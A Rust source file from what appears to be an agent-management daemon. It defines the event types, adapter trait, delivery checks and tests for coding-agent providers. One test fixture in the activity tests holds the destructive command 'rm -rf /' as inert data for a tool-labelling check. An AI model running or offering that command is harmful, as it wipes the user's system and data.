        input_tokens: Option<u64>,
        output_tokens: Option<u64>,
        cache_read_tokens: Option<u64>,
        cache_write_tokens: Option<u64>,
        model: Option<String>,
    },
    /// Provider has evaluated execution settings; values are normalized evidence.
    ExecApplied { turn_id: String, outcomes: BTreeMap<String, SettingOutcome> },
    /// The agent asks the user structured questions and waits for answers.
    QuestionRequested { provider_request_id: String, title: String, questions: Vec<UserQuestion> },
    /// The provider's own task list for this turn, complete each time: the list
    /// replaces what came before rather than patching it, and an empty list means
    /// the bot cleared it. Shown under the conversation; never message text.
    PlanUpdated {
        items: Vec<PlanItem>,
    },
    /// A plan proposed while in plan mode; the turn ends without acting.
    PlanProposed { markdown: String },
    /// Normalized usage with nullable buckets; emitted only for valid provider reports.
    UsageReport { turn_id: String, report: UsageReport },
    TurnCompleted,
    TurnCancelled,
    /// The provider began a turn nobody asked for: a background task it started
    /// earlier has finished, or a wake-up it set is due. Internal to the daemon.
    OwnTurnStarted { turn_id: String },
    /// The provider is at work without anything to show, such as Codex
    /// thinking. It only says that the turn is not silent.
    Working,
    /// Messages sent into this turn that the provider never took: it ended first. Only an
    /// adapter whose provider confirms each message it reads sends this. Internal to the daemon.
    SteersUnread { turn_id: String, texts: Vec<String> },
    /// What the provider runs in the background changed. It carries no list: the
    /// daemon asks `background_tasks`, so there is one answer. Internal to the daemon.
    BackgroundTasksChanged,
    /// Something the provider wants the owner to know that ends no turn.
    /// `kind` separates the agent's own configuration warnings from messages
    /// about this conversation: a configuration warning belongs on the runtime
    /// row, while a conversation notice stays in the transcript.
    Notice { text: String, kind: NoticeKind },
    /// Positive provider evidence that the provider took the prompt for the
    /// active turn. Emitted at most once per prompt; internal to the daemon.
    PromptAccepted,
    /// Positive provider evidence that the current context cannot accept more input.
    ContextExhausted,
    /// Provider-structured evidence about a failed turn, emitted immediately
    /// before the terminal `Error`. `retry_after_secs` is set only when the
    /// provider states a wait or reset explicitly. Internal to the daemon.
    RecoveryHint {
        kind: RecoveryHintKind,
        retry_after_secs: Option<u64>,
    },
    /// The provider's conversation context changed. `context_lost` is true only
    /// when earlier context is genuinely gone (a fresh session), not a summary.
    ContextChanged {
        reason: ContextChangeReason,
        context_lost: bool,
    },
    Error {
        message: String,
    },
    SessionIdle,
}

pub type EventSender = mpsc::Sender<AgentEvent>;

/// What a free liveness check found for an idle provider process (10 December
/// 2026, reliability item 4). The check never sends a model prompt: `Alive` means
/// the child answered a protocol request that costs no provider tokens within the
/// adapter's own bound.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Liveness {
    /// The child answered a free protocol request.
    Alive,
    /// The child process is gone, or its output stream has closed.
    Dead,
    /// The child process exists but did not answer within the probe's bound.
    Unresponsive,
    /// This adapter has no free probe, or holds no handle for the conversation.
    /// Nothing is claimed either way.
    #[default]
    Unknown,
}

/// Safe-to-surface process state collected for a stalled provider turn.
/// stderr remains transient here; callers must filter it before persistence/UI.
#[derive(Debug, Clone, Default)]
pub struct AgentDiagnostic {
    pub process_running: Option<bool>,
    pub stderr_tail: Option<String>,
    pub api_retry_count: Option<u32>,
    pub api_retry_http_status_seen: bool,
    pub api_retry_connection_failure: bool,
    /// 10 December 2026 (reliability T4): how many stdout lines the reader could
    /// not parse as the provider's protocol, and the last of them (bounded by
    /// the adapter). A CLI that prints its failure as text produced no event at
    /// all, so this is the only evidence the timeout detail can carry. The field
    /// is transient: the daemon sanitizes it before persistence.
    pub unparsed_lines: u32,
    pub unparsed_tail: Option<String>,
}

/// How a provider applies a changed model to a conversation that already has
/// provider context. `KeepsSession` means the next prompt carries the new model
/// into the same provider session, so nothing is lost; `NewSession` means the
/// provider cannot switch inside a chat, so Retinue has to start a fresh one,
/// say so, and hand it a bounded recap. Defaulting to `NewSession` keeps the
/// honest answer for any adapter that has not proved otherwise.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub enum ModelSwitch { KeepsSession, #[default] NewSession }
impl ModelSwitch {
    pub fn as_str(self) -> &'static str { match self { Self::KeepsSession => "keepsSession", Self::NewSession => "newSession" } }
}

/// A user message's text in the form a delivery check compares, or `None` when
/// it is too short to be evidence: "ok" sits inside half of any conversation.
///
/// Whitespace is collapsed, so a provider that re-wrapped the text it replayed
/// still matches. The check may therefore only ever answer "present" when it is
/// sure: an "absent" answer is what allows one automatic resend, and a message
/// the agent already has must never be sent twice.
pub fn delivery_text(text: &str) -> Option<String> {
    let normalized = text.split_whitespace().collect::<Vec<_>>().join(" ");
    (normalized.len() >= 8).then_some(normalized)
}

/// Whether one of the provider's own recorded user messages carries `text`.
/// `Some(true)` present, `Some(false)` absent, `None` when the record is empty
/// or the text is too short to compare. An empty record is never "absent".
pub fn delivery_verdict<'a>(recorded: impl IntoIterator<Item = &'a str>, text: &str) -> Option<bool> {
    let wanted = delivery_text(text)?;
    let mut any = false;
    let present = recorded.into_iter().any(|message| {
        any = true;
        delivery_text(message).is_some_and(|message| message.contains(&wanted))
    });
    any.then_some(present)
}

#[async_trait]
pub trait AgentAdapter: Send + Sync {
    /// The provider's own way of applying a new model between turns. Override
    /// only with a file:line proof that the adapter really sends the model on
    /// the next prompt of the same provider session.
    fn model_switch(&self) -> ModelSwitch { ModelSwitch::NewSession }
    /// Return a profile-scoped model catalog. Adapters that do not support
    /// discovery keep source compatibility and report `Unsupported` by default.
    async fn model_catalog(&self, _runtime: &RuntimeSpec) -> Result<ModelCatalog, AdapterError> {
        Err(AdapterError::Unsupported("model catalog is unavailable".into()))
    }
    /// Use the discovered CLI version when catalog commands differ by version.
    async fn model_catalog_for_version(&self, runtime: &RuntimeSpec, _version: Option<&str>) -> Result<ModelCatalog, AdapterError> {
        self.model_catalog(runtime).await
    }
    /// Returns a provider's structured account quota response when the native
    /// protocol exposes one. `environment` is the account's folder overlay, so
    /// a named account's own sign-in is the one read. Callers must normalize
    /// the response before persistence/UI.
    async fn read_account_quota(&self, _runtime: &RuntimeSpec, _environment: &[(String, String)]) -> Result<Value, AdapterError> {
        Err(AdapterError::Unsupported("account quota is unavailable".into()))
    }
    /// Spends one banked reset credit on the owner's account. The daemon calls
    /// this only after its owner card is approved; the adapter never decides.
    async fn consume_reset_credit(&self, _runtime: &RuntimeSpec, _environment: &[(String, String)], _idempotency_key: &str, _credit_id: Option<&str>) -> Result<String, AdapterError> {
        Err(AdapterError::Unsupported("reset credits are unavailable".into()))
    }
    /// Supplies per-turn instruction hash context. Defaults preserve source
    /// compatibility for providers whose instruction lifecycle is adapter-local.
    async fn set_instruction_hash_context(&self, _session_id:&str, _desired:Option<String>, _baseline:Option<String>) {}
    /// Performs option preparation that can fail before a user prompt is
    /// admitted. Implementations must not send the user prompt here.
    async fn preflight_exec_options(&self, _options:&ExecOptions) -> Result<(),AdapterError> { Ok(()) }
    /// Returns a transient process snapshot for timeout diagnostics. Provider
    /// stderr must be sanitized before it is emitted, logged, or persisted.
    async fn diagnostic(&self, _session_id: &str) -> Option<AgentDiagnostic> { None }
    /// A free liveness check for an idle provider process (10 December 2026,
    /// reliability item 4): no prompt, no model call. The default claims nothing,
    /// which is the honest answer for an adapter with no such request.
    async fn liveness(&self, _session_id: &str) -> Liveness { Liveness::Unknown }
    /// Whether this conversation's process still owes work after its turn: a server or
    /// watcher it started, a wake-up it scheduled. Closing the process would end that
    /// silently. The default claims nothing.
    async fn holds_background_work(&self, _session_id: &str) -> bool { false }
    /// What this conversation's process runs in the background now. `None` when the
    /// provider cannot say, which is not the same as nothing.
    async fn background_tasks(&self, _session_id: &str) -> Option<Vec<BackgroundTask>> { None }
    /// Ends one of them. `Ok` only when the provider confirmed it.
    async fn stop_background_task(&self, _session_id: &str, _task_id: &str) -> Result<(), AdapterError> {
        Err(AdapterError::Unsupported("This coding agent cannot stop one piece of background work.".into()))
    }
    /// Marks this conversation's provider connection stale, so the next prompt
    /// or retry starts a fresh provider process and resumes the provider
    /// session. An adapter that never reuses a process ignores it. Called after
    /// a start timeout and when the machine has slept, never for a turn that is
    /// producing output.
    async fn mark_stale(&self, _session_id: &str) {}
    /// Ends the shared processes that serve no conversation now, so the next conversation
    /// starts a fresh one. An adapter that keeps none ignores it.
    async fn close_idle_processes(&self) {}
    /// Whether the provider's own record of the conversation contains `text`
    /// as a user message: `Some(true)` present, `Some(false)` absent, `None`
    /// when the adapter cannot tell (no history, an error, a timeout). Only the
    /// last completed check matters: callers use it to resolve a delivery that
    /// was never acknowledged, and never resend on `None`.
    async fn last_user_message_recorded(&self, _handle: &SessionHandle, _text: &str) -> Result<Option<bool>, AdapterError> { Ok(None) }
    /// The operating-system process serving this conversation, when the adapter
    /// can name a live one. Observation only: the daemon reads it to attribute a
    /// local dev-server listener to the conversation that started it, and nothing
    /// decides anything from it. `None` is always a safe answer.
    async fn process_id(&self, _session_id: &str) -> Option<u32> { None }
    async fn probe(&self, runtime: &RuntimeSpec) -> Result<ProbeResult, AdapterError>;
    async fn new_session(
        &self,
        runtime: &RuntimeSpec,
        req: NewSessionRequest,
        events: EventSender,
    ) -> Result<SessionHandle, AdapterError>;
    async fn resume_session(
        &self,
        runtime: &RuntimeSpec,
        req: ResumeSessionRequest,
        events: EventSender,
    ) -> Result<SessionHandle, AdapterError>;
    async fn prompt(&self, handle: &SessionHandle, req: PromptRequest) -> Result<(), AdapterError>;
    /// Adds text to the turn that is running right now. Only runtimes that can
    /// steer a live turn for real implement this; every other adapter keeps
    /// source compatibility and reports `Unsupported` by default.
    async fn steer(&self, _handle: &SessionHandle, _req: SteerRequest) -> Result<SteerOutcome, AdapterError> {
        Err(AdapterError::Unsupported("steering is unavailable for this runtime".into()))
    }
    async fn cancel(&self, handle: &SessionHandle) -> Result<(), AdapterError>;
    async fn reply_permission(
        &self,
        provider_request_id: &str,
        choice: &str,
    ) -> Result<(), AdapterError>;
    /// Answers a `QuestionRequested`; `None` dismisses it. Keys are question ids,
    /// values the chosen labels or the user's own text.
    async fn answer_question(&self, _provider_request_id: &str, _answers: Option<BTreeMap<String, Vec<String>>>) -> Result<(), AdapterError> {
        Err(AdapterError::Unsupported("This runtime does not ask structured questions.".into()))
    }
    async fn close_session(&self, handle: &SessionHandle) -> Result<(), AdapterError>;
    /// Stops adapter-owned provider processes during daemon shutdown.
    async fn shutdown(&self) {}
}

#[cfg(test)]
mod exec_option_tests {
    use super::*;

    #[test]
    fn old_adapter_request_shapes_default_exec_options_and_new_fields_are_camel_case() {
        let new:NewSessionRequest=serde_json::from_value(serde_json::json!({"sessionId":"s","projectPath":"."})).unwrap();
        let resume:ResumeSessionRequest=serde_json::from_value(serde_json::json!({"sessionId":"s","providerSessionId":"p","projectPath":"."})).unwrap();
        let prompt:PromptRequest=serde_json::from_value(serde_json::json!({"turnId":"t","text":"hello"})).unwrap();
        assert_eq!(new.exec_options.max_concurrency,1);assert_eq!(resume.exec_options.max_concurrency,1);assert!(prompt.exec_options.env.is_empty());
        let encoded=serde_json::to_value(ExecOptions::default()).unwrap();assert!(encoded.get("serviceTier").is_some());assert!(encoded.get("maxConcurrency").is_some());assert!(encoded.get("service_tier").is_none());
        assert_eq!(serde_json::to_value(EvidenceKind::ProviderEcho).unwrap(),"provider_echo");
    }
    #[test]
    fn instruction_sha256_is_standard_and_empty_is_absent(){assert_eq!(instruction_sha256("abc").as_deref(),Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"));assert_eq!(instruction_sha256(""),None);}

    /// The delivery check may only answer "absent" when it is sure, because
    /// "absent" is what allows one automatic resend.
    #[test]
    fn a_delivery_verdict_needs_real_text_and_a_real_record() {
        let record = ["Please fix the failing test", "Now use auto mode"];
        assert_eq!(delivery_verdict(record, "Now use auto mode"), Some(true));
        assert_eq!(delivery_verdict(record, "A message that never arrived"), Some(false));
        // No record at all is "cannot tell", never "absent".
        assert_eq!(delivery_verdict([], "A message that never arrived"), None);
        // Short text sits inside half a conversation.
        assert_eq!(delivery_verdict(record, "ok"), None);
        assert_eq!(delivery_verdict(record, "   "), None);
        // A provider that re-wrapped the replayed text still matches.
        assert_eq!(delivery_verdict(["hello   there\nand more"], "hello there"), Some(true));
        assert_eq!(delivery_text("  a \n b  "), None, "two letters is not evidence");
    }

    #[test]
    fn recovery_hint_and_context_changed_serialize_with_expected_names() {
        let hint = AgentEvent::RecoveryHint { kind: RecoveryHintKind::AuthRequired, retry_after_secs: None };
        assert_eq!(serde_json::to_value(&hint).unwrap(), serde_json::json!({"type":"recovery_hint","payload":{"kind":"authRequired","retry_after_secs":null}}));
        let hint = AgentEvent::RecoveryHint { kind: RecoveryHintKind::RateLimited, retry_after_secs: Some(30) };
        assert_eq!(serde_json::to_value(&hint).unwrap(), serde_json::json!({"type":"recovery_hint","payload":{"kind":"rateLimited","retry_after_secs":30}}));
        let changed = AgentEvent::ContextChanged { reason: ContextChangeReason::FreshSession, context_lost: true };
        assert_eq!(serde_json::to_value(&changed).unwrap(), serde_json::json!({"type":"context_changed","payload":{"reason":"fresh_session","context_lost":true}}));
        assert_eq!(serde_json::to_value(AgentEvent::ContextChanged { reason: ContextChangeReason::Compaction, context_lost: false }).unwrap()["payload"]["reason"], "compaction");
        assert_eq!(RecoveryHintKind::Overloaded.as_str(), "overloaded");
        assert_eq!(ContextChangeReason::FreshSession.as_str(), "fresh_session");
    }


    #[test]
    fn usage_report_cost_is_cumulative_defaults_false_and_serializes_camel_case() {
        let report: UsageReport = serde_json::from_value(serde_json::json!({
            "inputTokens": 1, "outputTokens": 2, "cacheReadTokens": null, "cacheWriteTokens": null,
            "reasoningTokens": null, "usageStatus": "reported", "providerUpdateId": "1",
            "contextUsed": null, "contextSize": null, "model": null, "costMinor": null,
            "costCurrency": "USD", "reportedCostDecimal": "0.0015894"
        })).unwrap();
        assert!(!report.cost_is_cumulative);
        assert_eq!(report.reported_cost_decimal.as_deref(), Some("0.0015894"));
        let mut report = report;
        report.cost_is_cumulative = true;
        let encoded = serde_json::to_value(&report).unwrap();
        assert_eq!(encoded["costIsCumulative"], true);
        assert!(encoded.get("cost_is_cumulative").is_none());
    }
}

#[cfg(test)]
mod activity_tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn readable_tool_activity_covers_all_provider_shapes() {
        for (kind, raw, label, category) in [
            ("Bash", json!({"input":{"command":"cargo test\nWrite-Output done"}}), "Ran cargo test", "command"),
            ("Glob", json!({"input":{"pattern":"**/*.ts"}}), "Searched **/*.ts", "search"),
            ("Grep", json!({"input":{"pattern":"TODO","path":"src"}}), "Searched TODO in src", "search"),
            ("Read", json!({"input":{"file_path":"src/main.ts"}}), "Read src/main.ts", "read"),
            ("Edit", json!({"input":{"file_path":"src/main.ts"}}), "Edited src/main.ts", "file"),
            ("commandExecution", json!({"command":"npm test"}), "Ran npm test", "command"),
            ("webSearch", json!({"action":{"query":"Rust docs"}}), "Searched Rust docs", "search"),
            ("read", json!({"locations":[{"path":"README.md"}]}), "Read README.md", "read"),
            ("execute", json!({"rawInput":{"command":"cargo check"}}), "Ran cargo check", "command"),
            ("WebFetch", json!({"input":{"url":"https://example.com/private?q=secret"}}), "Fetched example.com", "search"),
        ] {
            let activity = tool_activity(kind, &raw, kind);
            assert_eq!(activity.label, label, "{kind}");
            assert_eq!(activity.category, category, "{kind}");
        }
        let activity = tool_activity("Bash", &json!({"command":"x".repeat(200)}), "Bash");
        assert!(activity.label.chars().count() <= 85);
        assert_eq!(tool_activity("other", &json!({}), "Reviewed dependencies").label, "Reviewed dependencies");
        assert_eq!(tool_activity("read", &json!({}), "Read README.md").label, "Read README.md");
        assert_eq!(tool_activity("execute", &json!({}), "cargo test\necho done").label, "Ran cargo test");
    }

    #[test]
    fn audit_followups_keep_paths_identity_and_file_counts() {
        let long = "C:/Users/someone/very/deep/folder/structure/that/goes/on/and/on/more/and/more/src/file.ts";
        // F3: a long path keeps its file name (shortened from the left).
        let read = tool_activity("Read", &json!({"input":{"file_path":long}}), "Read");
        assert_eq!(read.category, "read");
        assert!(read.label.starts_with("Read …"), "{}", read.label);
        assert!(read.label.ends_with("file.ts"), "{}", read.label);
        // F3: the path in "pattern in path" is shortened from the left too.
        let grep = tool_activity("Grep", &json!({"input":{"pattern":"needle","path":long}}), "Grep");
        assert!(grep.label.starts_with("Searched needle in …"), "{}", grep.label);
        assert!(grep.label.ends_with("file.ts"), "{}", grep.label);
        // F4: a non-shell tool with a `command` argument stays a tool.
        let mcp = tool_activity("mcpToolCall", &json!({"arguments":{"command":"rm -rf /"}}), "mcpToolCall");
        assert_eq!(mcp.category, "tool");
        assert!(!mcp.label.starts_with("Ran"), "{}", mcp.label);
        // F5: a multi-file change names the count.
        let changes = tool_activity("fileChange", &json!({"changes":[{"path":"a.ts"},{"path":"b.ts"},{"path":"c.ts"}]}), "fileChange");
        assert_eq!(changes.category, "file");
        assert_eq!(changes.label, "Edited 3 files");
        // F6: NotebookRead (no underscore) is a read.
        assert_eq!(tool_activity("NotebookRead", &json!({}), "NotebookRead").category, "read");
    }
}

#[cfg(test)]
mod plan_tests {
    use super::*;
    use serde_json::json;

    /// 23 December 2026: the adapters accepted only the five names an owner may
    /// type, so an employee with a named account or a stored secret never started.
    #[test]
    fn an_account_or_a_secret_reaches_the_process_and_nothing_else_does() {
        let mut options = ExecOptions::default();
        options.env.insert("CLAUDE_CONFIG_DIR".into(), "/data/accounts/work".into());
        assert!(options.spawn_env().is_err(), "a name nobody vouched for is still refused");
        options.trusted_env.insert("CLAUDE_CONFIG_DIR".into());
        let changes = options.spawn_env().unwrap();
        assert!(changes.contains(&("CLAUDE_CONFIG_DIR", Some("/data/accounts/work"))));
        for key in CLAUDE_CREDENTIAL_KEYS { assert!(changes.contains(&(key, None)), "{key} would bill another account"); }
        options.env.insert("ANTHROPIC_API_KEY".into(), "from the vault".into());
        options.trusted_env.insert("ANTHROPIC_API_KEY".into());
        let changes = options.spawn_env().unwrap();
        assert!(changes.contains(&("ANTHROPIC_API_KEY", Some("from the vault"))) && !changes.contains(&("ANTHROPIC_API_KEY", None)));
        options.env.insert("ANTHROPIC_API_KEY".into(), "bad\0value".into());
        assert!(options.spawn_env().is_err());
        assert_eq!(ExecOptions::default().spawn_env().unwrap(), [], "without an account nothing is taken away");
    }

    #[test]
    fn the_todo_tool_is_named_the_same_way_in_every_provider() {
        for name in ["TodoWrite", "todowrite", "todo_write", "Write Todos", "updateTodos"] {
            assert!(is_plan_tool(name), "{name}");
        }
        // Retinue's own `update_todos`, under the MCP server's prefix.
        for name in ["mcp__retinue__update_todos", "retinue_update_todos", "update_todos"] {
            assert!(is_plan_tool(name), "{name}");
        }
        for name in ["Edit", "todowrite_file", "read", "Task", "retinue_update_todos_and_more"] {
            assert!(!is_plan_tool(name), "{name}");
        }
    }

    #[test]
    fn every_provider_status_spelling_normalizes_to_three_states() {
        assert_eq!(plan_status("pending"), PlanItemStatus::Pending);
        assert_eq!(plan_status("in_progress"), PlanItemStatus::InProgress);
        assert_eq!(plan_status("inProgress"), PlanItemStatus::InProgress);
        assert_eq!(plan_status("completed"), PlanItemStatus::Completed);
        // Anything the provider invents is pending, never completed.
        assert_eq!(plan_status("blocked"), PlanItemStatus::Pending);
        assert_eq!(plan_status(""), PlanItemStatus::Pending);
        assert_eq!(PlanItemStatus::InProgress.as_str(), "in_progress");
    }

    #[test]
    fn a_todo_array_becomes_the_step_list_and_skips_entries_without_text() {
        let todos = json!([
            {"content": "Read the failing test", "status": "completed", "activeForm": "Reading"},
            {"content": "  Fix the parser  ", "status": "in_progress"},
            {"content": "", "status": "pending"},
            {"status": "pending"},
            {"text": "Run the suite", "status": "pending"},
        ]);
        assert_eq!(
            plan_items_from_todos(Some(&todos)),
            vec![
                PlanItem { text: "Read the failing test".into(), status: PlanItemStatus::Completed },
                PlanItem { text: "Fix the parser".into(), status: PlanItemStatus::InProgress },
                PlanItem { text: "Run the suite".into(), status: PlanItemStatus::Pending },
            ]
        );
        // Antigravity's own checklist spells the step `title` and a finished one `done`.
        let steps = json!([
            {"title": "Read the parser", "status": "done"},
            {"title": "Fix the totals", "status": "pending"},
        ]);
        assert_eq!(
            plan_items_from_todos(Some(&steps)),
            vec![
                PlanItem { text: "Read the parser".into(), status: PlanItemStatus::Completed },
                PlanItem { text: "Fix the totals".into(), status: PlanItemStatus::Pending },
            ]
        );
        assert!(plan_items_from_todos(None).is_empty());
        assert!(plan_items_from_todos(Some(&json!({"todos": []}))).is_empty());
    }

    #[test]
    fn a_step_text_is_capped_so_a_provider_cannot_store_a_wall_of_text() {
        let long = "x".repeat(PLAN_TEXT_LIMIT + 200);
        let item = PlanItem::new(&long, "pending");
        assert_eq!(item.text.chars().count(), PLAN_TEXT_LIMIT);
        let many: Vec<Value> = (0..PLAN_ITEMS_LIMIT + 5).map(|n| json!({"content": format!("step {n}"), "status": "pending"})).collect();
        assert_eq!(plan_items_from_todos(Some(&json!(many))).len(), PLAN_ITEMS_LIMIT);
    }

    #[test]
    fn a_plan_event_round_trips_with_snake_case_statuses() {
        let event = AgentEvent::PlanUpdated { items: vec![PlanItem { text: "Fix it".into(), status: PlanItemStatus::InProgress }] };
        let wire = serde_json::to_value(&event).unwrap();
        assert_eq!(wire["type"], "plan_updated");
        assert_eq!(wire["payload"]["items"][0]["status"], "in_progress");
        assert_eq!(wire["payload"]["items"][0]["text"], "Fix it");
        let back: AgentEvent = serde_json::from_value(wire).unwrap();
        assert!(matches!(back, AgentEvent::PlanUpdated { items } if items.len() == 1 && items[0].status == PlanItemStatus::InProgress));
    }
}

pub mod auto_approve;
pub mod recovery;
